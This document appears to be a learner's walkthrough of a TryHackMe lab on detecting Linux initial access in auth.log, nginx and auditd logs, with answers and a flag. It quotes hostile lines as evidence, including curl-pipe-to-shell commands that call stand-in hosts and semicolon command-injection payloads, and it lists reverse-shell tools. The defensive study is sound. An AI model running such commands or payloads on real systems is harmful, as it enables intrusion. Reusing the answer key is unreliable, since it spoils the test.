# Linux Threat Detection 1

Explore how attackers break into Linux systems and how you can detect this in logs.

## Task 1: Introduction

### Why This Section Is Important

With the rise of AI, cloud computing, and the Internet of Things (`IoT`), Linux systems are increasingly prevalent. However, most breaches (`breaches`) against Linux still begin with common and well-known Initial Access techniques (the first step with which the attacker enters the environment/system). In this room you will learn how to detect those techniques using the logs from **Linux Logging for SOC**.

### Learning Objectives

* Understanding the role and security risk of SSH in Linux environments.
* Understanding how Internet-exposed services (`Internet-exposed services`) can lead to a breach.
* Using process tree analysis (`process tree analysis`) to identify the origin of an attack.
* Practicing detection of Initial Access techniques in realistic labs.

### Prerequisites

* Completed room **Linux Logging for SOC**.
* Understanding the concept of MITRE ATT&CK tactics and techniques (for example, `Initial Access` as a tactic and specific techniques that fall under it).
* Resourcefulness in a Linux terminal (without GUI).
* Readiness for deeper analysis of threat detection on Linux.

### Lab Access and Login Credentials

* The machine is started with `Start Lab Machine` (in split view, in about two minutes; if not visible, `Show Split View` at the top of the task is used).
* For tasks requiring `root` privileges, `sudo su` is used.
* Alternatively, access via VPN with `SSH`:
* **Username:** `ubuntu`
* **Password:** `Secure!`
* **IP address:** `MACHINE_IP` (the dynamic IP address of the machine once started)
* **Connection via:** `SSH`



---

### Extra Notes for SOC / DFIR / Interviews

* **What Initial Access is in MITRE ATT&CK and why it is critical for SOC:** It is the point where the attacker first gains a foothold in the system/network (for example via compromised SSH access, weak/stolen credentials, or a service exposed to the internet). If caught here, further movement (`lateral movement`, `privilege escalation`, `exfiltration`) is prevented.
* **Why Process Tree Analysis is so powerful in Linux:** When the attacker gains Initial Access (for example via a web server like `nginx`/`apache` or via `sshd`), the processes they start afterward (for example `sh`, `bash`, `curl`, `wget`, `python3`, `nc`) often have an atypical parent process (`parent process` / `PPID`). Tracking the `parent -> child` chain helps immediately see where the access came from.
* **Useful commands for quick orientation when you bring up the VM machine:**
* `whoami` and `id` = checking the current user and privileges.
* `ps auxf` or `pstree -p` = viewing the hierarchy/tree of processes and PIDs.
* `sudo su` = switching to a `root` session when the task requires it.



---

## Task 2: Initial Access via SSH

> Secure Shell (SSH) refers to a cryptographic network protocol used in secure communication between devices. SSH encrypts data using cryptographic algorithms, such as Advanced Encryption System (AES) and is often used when logging in remotely to a computer or server.
> Another Definiton:
> Secure Shell (SSH) is a standard means of remote access on Linux and macOS systems. It allows a user to connect to another system via an encrypted tunnel, commonly authenticating through a password, certificate or the use of an asymmetric encryption key pair.

### 1. Popularity of SSH and Why It Is a Common Target

* SSH is one of the most common ways for Initial Access on Linux servers a popular remote access service used by IT teams around the world.
* Almost every Linux machine exposed to the internet has SSH enabled, and Shodan in 2025 reports over 40 million such machines.
* Some administrators use more secure authentication with SSH keys (`key-based authentication`), while others still rely on weak passwords and leave systems vulnerable to brute-force attacks.

### 2. Initial Access via SSH and MITRE ATT&CK

* Similar to RDP on Windows, SSH is simultaneously powerful and often poorly protected both protocols are tracked under the MITRE technique **External Remote Services (`T1133`)**.
* Many threat groups use huge botnets to scan the internet for exposed SSH and gain access in two main ways: via a stolen key or via a cracked/weak password.

### 3. Typical Risks in Key-Based Authentication

* Attackers access a service or source code where private SSH keys are stored (for example a GitHub repository or an Ansible automation server containing SSH credentials).
* Attackers steal SSH keys for the server by infecting the administrator's laptop with data stealer malware.

### 4. Additional Risks in Password-Based Authentication

* An IT administrator sets a weak SSH password for a quick test and forgets to change/revert it.
* IT support enables SSH for an external contractor (`contractor`) who sets the password `"12345678"`.
* A network engineer unintentionally exposes an old and insecure SSH server to the internet.

### 5. Real-World Examples and More Advanced Risks

* Most real-world attacks against Linux, such as those by the **Outlaw** group, start precisely from one of the scenarios above.
* Besides that, there are also more advanced risks such as a vulnerability in the SSH server itself (for example the mentioned Erlang/OTP or SSH session hijacking), which are covered in more advanced rooms.

### 6. Practical Task and Logs in VM

* The virtual machine is opened and SSH logs are analyzed, starting with:
```bash
cat /var/log/auth.log | grep "sshd"

```



### How to Solve the Two Questions in Task 2 on the Machine

Since the answers depend on the specific logs on your started Lab machine (and not on static text in the task), here is how exactly to find and verify them:

1. **First question: When did the ubuntu user log in via SSH for the first time? (format like 2023-09-16)**
* Check `sshd` entries in `/var/log/auth.log` (and possibly rotated/compressed logs like `/var/log/auth.log.1` or `/var/log/auth.log*.gz` if there are older entries).
* Look for successful logons for user `ubuntu` (for example `Accepted publickey for ubuntu` or `Accepted password for ubuntu`, or the corresponding entry from `sshd` in the log) and find the earliest date when the successful logon for `ubuntu` occurred.
* Write the date in format `YYYY-MM-DD`.
* I found it with the command: `zgrep -h "sshd.Accepted . for ubuntu" /var/log/auth.log* 2>/dev/null | sort | head -n 1` (`Jas go najdov so komandata :    zgrep -h "sshd.Accepted . for ubuntu" /var/log/auth.log* 2>/dev/null | sort | head -n 1`)
* **Answer:** `2024-10-22`

<img width="1284" height="847" alt="ubuntu ssh first time log in " src="https://github.com/user-attachments/assets/41518ebd-4302-4eb7-a2c1-573fe2fccbff" />

---

When the log has many lines, it is easiest to immediately filter only successful SSH logons for `ubuntu` and take the first line (`head -n 1`) that way you don't scroll through hundreds of lines with `Server listening`, `Disconnected`, and `Failed`.

#### Easiest Command for First Line (`head -n 1`)

Run this command to give you the very first successful login of `ubuntu` via SSH (including rotated logs if any):

```bash
zgrep -h "sshd.*Accepted .* for ubuntu" /var/log/auth.log* 2>/dev/null | sort | head -n 1

```

* If you want only in the current `/var/log/auth.log`:
```bash
grep "sshd.*Accepted .* for ubuntu" /var/log/auth.log | head -n 1

```


* **Verification:** Only one line should come out containing `Accepted publickey for ubuntu` or `Accepted password for ubuntu`, with a date at the beginning.
* The command with `| sort | head -n 1` guarantees that you will see the very first record line without missing something above.

#### Most Common Issue If Empty or Another Line Comes Out

* If it gives you nothing with `Accepted`, check all `sshd` lines for `ubuntu` with `grep "sshd" /var/log/auth.log | grep "ubuntu" | head -n 10` to see how the first event was recorded.
* If you have multiple logs (`auth.log` and `auth.log.1`), `zgrep -h ... /var/log/auth.log*` searches all of them at once, and `sort` orders them chronologically by date and time at the start of the line.

2. **Second question: Did the ubuntu user use SSH keys instead of a password for the above found date? (Yea/Nay)**
* Look at that same successful logon from that found date in the log:
* If the method is `publickey` (SSH key) the answer is `Yea`.
* If the method is `password` (password) the answer is `Nay`.


* **Answer:** `Yea`



---

### Extra Notes for SOC / DFIR / Interviews

* **Useful commands for quick triage of SSH logs in `/var/log/auth.log`:**
* `grep "sshd" /var/log/auth.log | grep -i "ubuntu"` filters only `sshd` events related to `ubuntu`.
* `grep "sshd.*Accepted" /var/log/auth.log` shows only successful SSH logons (as opposed to `Failed password` / failed attempts).
* `zgrep "sshd.*Accepted" /var/log/auth.log*` checks across rotated/compressed logs if any.


* **What a SOC analyst looks for during SSH Initial Access:**
* Massive `Failed password` attempts from the same or multiple IP addresses → possible `brute-force` or `password spraying`.
* `Accepted publickey` from an unknown IP address, at an unusual time, or for a user rarely used → possible compromised private key (from GitHub, CI/CD, Ansible, or a stealer on an admin device).
* `Accepted password` → checking password strength, whether there were prior failed attempts, and what the user first executed right after the logon.



---

## Task 3: Detecting SSH Attacks

### 1. SSH Breach Example

The text sets up a typical real-world scenario:

1. An IT administrator enables public SSH access to the server.
2. Allows password-based authentication (`password-based authentication`).
3. Sets a weak password for one of the support users (`support users`).

When these three things come together, a breach via SSH becomes inevitable it is a matter of time until attackers guess the password. In such logs a brute force attack is usually seen followed by a successful intrusion via password, paying attention to three main indicators for malicious logons.

### 2. Detecting SSH Attacks

On Linux you don't have to learn dozens of complex fields like logon type (unlike Windows Event Logs), which makes log analysis more direct. The starting point can be simple: listing all successful SSH logons and analyzing several key fields:

```bash
ubuntu@thm-vm:~$ cat /var/log/auth.log | grep -E 'Accepted'
2025-08-19T14:00:02 thm-vm sshd[1013]: Accepted publickey for ansible from 10.14.105.255 port 18442 ssh2: [...]
2025-08-20T12:56:49 thm-vm sshd[2830]: Accepted password for jsmith from 54.155.224.201 port 51058 ssh2
2025-08-22T03:14:06 thm-vm sshd[2830]: Accepted password for jsmith from 196.251.118.184 port 51058 ssh2

```

How to distinguish legitimate from suspicious logons:

* **The logon of `ansible` (most likely legitimate):**
* Uses `public-key` authentication.
* Comes from an internal IP address (`10.14.105.255`), most likely an Ansible automation server.
* The time `14:00:02` matches a periodic scheduled task (`scheduled/periodic task`).
* However, for complete certainty you need to confirm that `10.14.105.255` really is an Ansible server and check the subsequent activity of that user for signs of compromise.


* **The two logons of `jsmith` (three red flags — `red flags`):**
1. Password-based authentication (`Password-based authentication`).
2. Logons from external IP addresses (`54.155.224.201` and `196.251.118.184` and from completely different networks/countries).
3. Time difference between logons (`12:56:49` vs. `03:14:06` one of the logons must be in the middle of the night for the user).



### 3. Four Questions for Final Verdict During Investigation (`Final Verdict`)

To reach a reliable conclusion whether a logon is malicious, you check:

* **Username:** Who is the owner of the account? Is it expected to log on at this time and from this IP address?
* **Source IP:** What do Threat Intelligence (`TI`) tools and internal records (`asset lookups`) say about the IP address? Is it trusted or malicious?
* **Login history:** Were there brute force attempts or other suspicious system events before the successful logon?
* **Next steps:** Is the logon suspicious and should the user's activities after the logon be analyzed immediately?

### How to Get the Exact 3 Answers from `/var/log/auth.log` on Your VM

In your lab, inside `/var/log/auth.log` there is a real record from a botnet brute-force attack ending with compromise of `root`. Execute these commands on the machine to directly see all three pieces of data:

1. **Find all failed SSH attempts (`brute force`)**
```bash
grep "sshd.*Failed password" /var/log/auth.log

```


* **1. When did the SSH password brute force start? (YYYY-MM-DD):**
Look at the first (earliest) line where massive `Failed password` attempts begin and take the date shown at the start of the line.
* **Answer:** `2025-08-21`

<img width="1313" height="788" alt="bruteforce start " src="https://github.com/user-attachments/assets/5a9507d2-390f-48c5-9be9-a02df33aaafe" />

---

* **2. Which four users did the botnet attempt to breach?** *(separated by comma, in alphabetical order)*
To immediately extract unique usernames from `Failed password` logs without tedious line-by-line reading, run this command:
```bash
grep "sshd.*Failed password" /var/log/auth.log | sed -E 's/.*Failed password for (invalid user )?([^ ]+) from.*/\2/' | sort -u

```


This will print the exact unique users already ordered alphabetically (`sort -u`). Write the four users separated by a comma and a space, for example: `user1, user2, user3, user4` (check whether in THM format it is written `a, b, c, d`).
* **Answer:** `root, roy, sol, user`

<img width="1321" height="399" alt="invalid users " src="https://github.com/user-attachments/assets/c1718c4c-5b0a-442e-9fe7-253077572d15" />

---

2. **Find the IP address that managed to breach `root**`
```bash
grep "sshd.*Accepted" /var/log/auth.log

```


* **3. Finally, which IP managed to breach the root user?**
In the output look for the line with `Accepted password for root from <IP_ADDRESS> ...` (right after the brute-force wave) and copy the exact IP address of the attacker.
* **Answer:** `91.224.92.79`

<img width="1318" height="846" alt="ip accepted for root" src="https://github.com/user-attachments/assets/9dccd7e7-54e4-4734-99cc-6e0a3701da29" />

---

### Extra Notes for SOC / DFIR & Interviews

* **Why in logs it says `Failed password for invalid user <name>` vs. `Failed password for <name>`:**
* When `sshd` writes `invalid user`, it means that username does not exist on the system at all (a common sign of a generic dictionary list from a botnet, e.g. `admin`, `test`, `oracle`, `postgres`).
* When it writes only `Failed password for root` (without `invalid user`), it means the user exists on the system, but the password was wrong this helps attackers do `username enumeration` if the system is not well protected.


* **What a SOC analyst does immediately after `Accepted password for root` from an external IP:**
1. Checks `session opened for user root` and the timeframe until `session closed` to see how long the attacker was inside.
2. Checks commands in `/root/.bash_history`, newly created users (`/etc/passwd`, `/etc/shadow`), new SSH keys in `/root/.ssh/authorized_keys`, cron jobs (`/etc/crontab`, `/var/spool/cron/`), and active processes/network connections (`ps auxf`, `ss -tulpn`).
3. Recommends immediately disabling `PermitRootLogin yes` and `PasswordAuthentication yes` in `/etc/ssh/sshd_config` and putting `Fail2Ban` or restriction by IP/VPN.



---

## Task 4: Initial Access via Services

### 1. Linux and Public Services

* Linux systems often host publicly accessible services or applications such as web servers, email servers, databases, and various development or IT management tools. They are also the core of most firewall or VPN solutions.
* When any of these applications is compromised, the entire Linux host is put at risk. This technique in MITRE ATT&CK is tracked under **`T1190` (`Exploit Public-Facing Application`)**.
* **Real-world examples from the text:**
* A CVE in **Zimbra Collaboration** allowed attackers to execute arbitrary OS commands.
* An exposed **Docker API** port served as an entry point in a series of cloud-infrastructure breaches.
* A CVE in **Palo Alto** firewalls gave attackers full control over the firewall's Linux operating system.
* WordPress `"plugins"` functionality is often abused to upload malware like `web shells` onto the system.



### 2. Using Application Logs

* If you want to see whether an email server was breached, naturally you look in email logs.
* But no application will write in a log: *"I am currently being exploited with a zero-day"*. Application logs rarely tell the whole story by themselves, but they provide unique artifacts for analysis:
* **Web logs:** for detecting various web attacks.
* **Database logs:** for suspicious SQL queries (`queries`).
* **VPN logs:** for abnormal events during VPN logon.
* **Other logs:** for specific events (for example banking transactions).



### 3. Web Application as Initial Access and the Example with TryPingMe

* Any publicly exposed application can lead to a breach of Linux — especially vulnerable web servers.
* **Example:** The IT team builds a simple web application **TryPingMe** where a user enters an IP for online ping. In the background the application executes the system command `ping -c 2 [YOUR-INPUT]` without any input filtering (`input filtering`).
* Attackers easily spot `command injection` on such input.

### 4. Analysis of Web Logs from the Example (`/var/log/nginx/access.log`)

In the example from the text:

* The first two requests (`10.2.33.10` with `host=3.109.33.76` and `10.12.88.67` with `host=54.36.19.83`) return `200` and look like normal ping to IP addresses.
* Then from `10.14.105.255` follow requests with `host=hello` (`500`), `host=whoami` (`500`), and then with a semicolon (`;`) as a command separator: `host=;whoami` (`200`) and `host=;ls` (`200`).
* **What you can conclude from the web logs alone:**
* `10.14.105.255` is most likely the IP address of the attacker.
* The `/ping` page is vulnerable to command injection and allows code/command execution.
* The attacker already executed OS commands like `whoami` and `ls`.
* The entire system is at risk due to the vulnerability in TryPingMe.



### How to Find the Two Answers from Task 4 on Your VM

In `/var/log/nginx/access.log` on your lab machine, the attacker continued with command injection via `/ping` (for example with URL-encoded characters like `%20` for space, `%2F` for `/`, `;`, `cat`, `open`, `python`, etc.).

1. **Find the path to the Python file the attacker attempted to open**
Run this command to see all suspicious `/ping` requests in the nginx log:
```bash
grep "/ping" /var/log/nginx/access.log

```


* If there is URL-encoding (for example `%20`, `%2F`, `%3B`), you can easily decode it so it is readable for you:
```bash
grep "/ping" /var/log/nginx/access.log | python3 -c 'import sys, urllib.parse; [print(urllib.parse.unquote(line.strip())) for line in sys.stdin]'

```


* Look in the decoded/original lines where the attacker mentions `.py` (a Python file) (for example with `cat`, `open`, or direct access to a path ending in `.py`).
* **1. What is the path to the Python file the attacker attempted to open?):** Write the exact path to the `.py` file that appears in the request (for example `/path/to/file.py`).
* **Answer:** `/opt/trypingme/main.py`

<img width="1193" height="751" alt="path for py file " src="https://github.com/user-attachments/assets/c8fd8caa-7cbb-4a9e-911f-85862ac3c563" />

---

2. **Look inside the opened Python file and extract the flag**
Once you see the exact path to the `.py` file, read the file on the machine:
```bash
cat <PATH_TO_PYTHON_FILE>

```


* **Verification:** The Python code in the file should be displayed, and inside (in a comment or variable) should be the corresponding flag.
* **2. Looking inside the opened file, what's the flag you see there?:** Copy the exact string flag that is inside the file.
* **Answer:** `THM{i_am_vulnerable!}`

<img width="1213" height="709" alt="flag for py file " src="https://github.com/user-attachments/assets/56dbbe44-55d1-4fc5-9b56-73a56da899e8" />

---

### Extra Notes for SOC / DFIR & Interviews

* **Why `;` (or `&&`, `|`, `$()`, ```) works in `ping -c 2 [YOUR-INPUT]`:** When the application pastes user input directly into a system shell without sanitization or parameterized call, characters like `;` end the first command (`ping ...`) and start the next command (`whoami`, `ls`, `cat ...`) under the user under which the web server runs (often `www-data`).
* **Why for `host=whoami` (without `;`) there is often status `500`:** `ping -c 2 whoami` tries to resolve the word `whoami` as a hostname in DNS, fails, and the application throws an error (`500 Internal Server Error`), whereas for `host=;whoami` the command after `;` is executed and returns `200`.
* **What you look for further in a real DFIR investigation after `T1190` web exploitation:**
1. Under which user the web server runs (`ps auxf` to see `nginx`/`apache`/`gunicorn` → `sh`/`bash` → `python3`/`curl`/`nc`).
2. Whether there are left `web shells` or modified files in the web directory (`/var/www/...`).
3. Whether the attacker opened a `reverse shell` to an external IP or tried to escalate privileges to `root`.



---

## Task 5: Detecting Service Breach

### 1. Building Process Tree (`Building Process Tree`)

* Application logs are not always available or useful — that is why most SOC teams rely on `process tree analysis` as a universal approach for detecting Initial Access.
* The text mentions a report from **Wiz**, where through a process tree it is visually shown how Selenium servers are breached and how that is seen in process creation logs.
* **Typical SOC scenario:** You get an alert for a suspicious command, for example `whoami`. You need to determine whether the IT team executed it for regular work or it is a service breach which is solved by building the process tree backward to the parent process (`PPID`).

### 2. Auditd and Tracking the Origin of `whoami` (`Auditd and Process Tree`)

* The suspicious command is searched with `ausearch -i -x whoami` (where `-i` interprets/displays values readably, and `-x` filters by executable command/program name).
* Then you go up the process tree with `--pid <PPID>` all the way to `PID 1` (the initial process of the OS).
* **In the example from the text:**
1. `whoami` (`pid=3907, ppid=3905, uid=ubuntu, syscall=execve, exe=/usr/bin/whoami`) is started by shell `/bin/sh -c whoami` (`pid=3905, ppid=3898, exe=/usr/bin/dash`).
2. That shell (`pid=3898`) is started by the Python web application `/usr/bin/python3 /opt/mywebapp/app.py` (`pid=3898, ppid=1, exe=/usr/bin/python3.12`).


* This immediately raises the key question: is the application breached and used as an entry point?

### 3. Listing All Child Processes (`Listing All Child Processes`)

* Instead of only asking whether `whoami` is normal, you can check all child processes of the application (`--ppid 3898`) to see more dangerous commands launched by it:
```bash
ausearch -i --ppid 3898 | grep 'proctitle'

```


* In the example from the text, alongside `whoami` and `ls -la`, a much more dangerous command is also seen:
`proctitle=/bin/sh -c curl [http://17gs9q1puh8o-bot.thm](http://17gs9q1puh8o-bot.thm) | sh` (downloading a script from the internet and executing it directly in a shell).

### 4. Connecting with TryPingMe via Auditd

* Now the same principle of tracking processes with `ausearch` is applied to the incident with TryPingMe on your virtual machine to see the whole picture from the application's process to the executed commands and opened reverse shell connection.

### How to Extract the Exact Answers for Task 5 on Your VM

Since the exact `PID`/`PPID` numbers and the program for the reverse shell depend on the logs on your VM, here are the exact steps with `ausearch` (best as `root`, i.e., after `sudo su`):

1. **Switch to `root` and search for the `whoami` process:**
Run `sudo su`, and then search the logs for `whoami`:
```bash
ausearch -i -x whoami

```


*(Verification: `SYSCALL` and `PROCTITLE` records for `whoami` are displayed, where you read the `pid` and `ppid` of the suspicious `whoami` call.)*
2. **Go up the process tree to the TryPingMe application:**
With `ausearch -i --pid <PPID>` (replace `<PPID>` with the number you got from `whoami`, and repeat upward by `ppid` if there is an intermediate shell like `/bin/sh`) find the process of the TryPingMe web application.
*(Verification: You see the line with the TryPingMe application and write down its `pid`.)*
3. **Check all child processes of TryPingMe for a reverse shell:**
List all child processes of the PID of TryPingMe:
```bash
ausearch -i --ppid <TRY_PING_ME_PID> | grep -E 'proctitle|exe='

```


*(Verification: You see all commands launched by the application and identify the program/command binary file used for the reverse shell — for example `python3`, `bash`, `sh`, `nc`, `perl`, `socat` — exactly as executed in the log.)*

#### What to Write in the Three Answer Fields

* **What is the PPID of the suspicious whoami command?** The value of `ppid` from the `SYSCALL` line of the suspicious `whoami` (often the shell that executed the command).
* **Answer:** `1018`

<img width="813" height="515" alt="what is ppid of suspicious whoami" src="https://github.com/user-attachments/assets/ca25e2c2-8780-436a-aa85-6e544d3f0b3e" />

---

* **Moving up the tree, what is the PID of the TryPingMe app?** The value of `pid` of the process representing the TryPingMe application.
* **Answer:** `577`

<img width="825" height="395" alt="pid for whoami 577" src="https://github.com/user-attachments/assets/1c990758-5a2b-4d32-9024-f22fb8f463f6" />

---

* **Which program did the attacker use to open a reverse shell?** The name of the program (for example `python3`, `bash`, `nc`, etc. according to what the log on your machine exactly shows).
* **Answer:** `python`

<img width="806" height="438" alt="python " src="https://github.com/user-attachments/assets/f99ea45d-af3c-44a5-a283-c63699f1ee60" />


---

### Extra Notes for SOC / DFIR & Interviews

* **Why `auditd` is crucial for SOC when the web log doesn't tell everything:** The web log shows what reached the HTTP route (for example `/ping`), but `auditd` (`execve`) shows which process actually executed in the OS, with which `uid`, with which arguments (`proctitle`), and under which parent (`ppid`).
* **Why `curl ... | sh` is a classic *"red alarm"* in process tree analysis:** A web server or application normally shouldn't download an external script and run it directly in a shell when you see `python3` or `nginx`/`apache` → `sh`/`bash` → `curl`/`wget`/`nc`/`python3`, that is a strong signal for command injection and an initial phase of post-exploitation / reverse shell.
* **What a `reverse shell` is:** A connection initiated from the compromised machine toward an external IP/port of the attacker, which often manages to bypass inbound firewall rules that block direct incoming connections to the machine.

---

## Task 6: Advanced Initial Access

### 1. Human-Led Attacks (`Human-Led Attacks`) on Linux

In the previous tasks Initial Access via SSH and publicly exposed services were covered. On Windows phishing and USB attacks are very often encountered, whereas on Linux which is mostly used as a server OS by technical people it is harder to trick administrators with classic phishing or malicious USB.

However, the risk remains real, especially when rushing, not checking content, or making a typing mistake:

| Scenario / Example | What Happens and Consequences |
| --- | --- |
| An IT member looks for a solution to a server issue and quickly runs a script from a forum: `curl [https://shadyforum.thm/fix.sh](https://shadyforum.thm/fix.sh) | bash` | A script from an untrusted source is piped directly into a shell and executed without inspection. |
| A developer wants to install Python package `fastapi` on the server, but makes a typo in one letter: `pip3 install fastpi` | The misspelled package was malware intentionally prepared and published by attackers (`typosquatting` / malicious package). |

### 2. Supply Chain Compromise (`Supply Chain Compromise`)

Although not unique only to Linux, `Supply Chain Compromise` is very important to understand: attackers first breach some software, package, library, or action, and then infect all users via the malicious update/version.

Because a typical Linux server uses hundreds of software dependencies (`dependencies`) maintained by different developers, such an attack can come from anywhere and at any time.

* **Examples from the text:**
* A backdoor in the **XZ Utils** library (related to SSH infrastructure) nearly led to a breach of millions of Linux servers.
* A breach in **tj-actions** led to the leak of thousands of secrets (`secrets`), such as SSH keys and access tokens.



### 3. Detecting the Attacks (`Detecting the Attacks`)

All Initial Access techniques described in this room can be discovered with `process tree analysis`.
The investigation process goes like this:

1. You start from a trigger — for example a SIEM alert for a suspicious command or a connection to a known malicious IP address.
2. You build a process tree to see which application or which user initiated the events (web server, internal application, or SSH session of an IT administrator).
3. You notice whether the activity is legitimate or is an indicator of malicious behavior.

<img width="1900" height="461" alt="advanced detection " src="https://github.com/user-attachments/assets/56afa02d-04b0-4ffa-854f-8fa55a091cb3" />

---

### Questions and Answers in Task 6

* **Which Initial Access technique is likely used if a trusted app suddenly runs malicious commands?**
* Concept / Answer: It is about `Supply Chain Compromise` (or `Exploit Public-Facing Application` / abuse of a compromised/infected application, where in the context of trusted software/dependency suddenly running malicious commands:).
* **Answer:** `Supply Chain Compromise`


* **Which detection method can you use to detect a variety of Initial Access techniques?**
* **Answer:** `Process tree analysis`



---

### Extra Notes for SOC / DFIR & Interviews

* **Why `curl ... | bash` is a dangerous habit:** When something is *"piped"* directly into `bash` or `sh`, you don't see what is being executed before it is run — even a single line with a reverse shell, cron persistence, stealing SSH keys, or modifying `sudoers` can execute immediately. In real work first the file is downloaded (`curl -sSL ... -o fix.sh`), read (`cat` / `less`), and its hash/source is checked.
* **Why `pip3 install fastpi` works as an attack (`typosquatting`):** Attackers register packages with names very similar to popular libraries (common typos), and during installation (for example via `setup.py` or installation hooks) code can execute in the context of the developer machine, CI/CD runner, or server.
* **How to connect `Process Tree` with `Supply Chain` in practice:** If a trusted application, CI/CD process, package manager, or service suddenly launches `sh`/`bash`, `curl`/`wget`, `python3`, or an unusual network connection, the process tree shows you exactly which process pulled that call and in which time window it happened.

---

## Task 7: Conclusion

The text summarizes the entire room dedicated to detecting how attacks on Linux begin (`Initial Access`) and prepares us for the next step in the attack lifecycle — how attacks continue after initial access (for example `execution`, `persistence`, `privilege escalation`, `lateral movement`, `exfiltration`).

It is emphasized that although process tree analysis (`process tree analysis`) seems complex at first, with a little practice and through a clearer SIEM interface it becomes an everyday tool in the work of a SOC analyst.

### Key Takeaways

* Attacks against SSH are very common, but are relatively easily detected through authentication logs (such as `/var/log/auth.log`).
* Exposed services are always a risk because compromising one application or service can lead to compromising the entire Linux system.
* Although classic phishing is not as common on Linux as on Windows, human-led attacks (`human-led`, such as unsafe scripts or typos when installing packages) and supply chain attacks (`supply chain attacks`) are completely real.
* Process tree analysis (`process tree analysis`) is the best universal approach for identifying Initial Access techniques.

---

### Extra Notes Step by Step with SOC / DFIR & Interviews

* **What follows after Initial Access (direction for further learning):** Once the attacker gets in (via SSH, exposed service, human-led, or supply chain), they usually continue with `Execution` and `Persistence` (scripts, `authorized_keys`, `cron`, services), `Privilege Escalation` (to `root`), `Credential Access`, and `Lateral Movement` / `Exfiltration`.
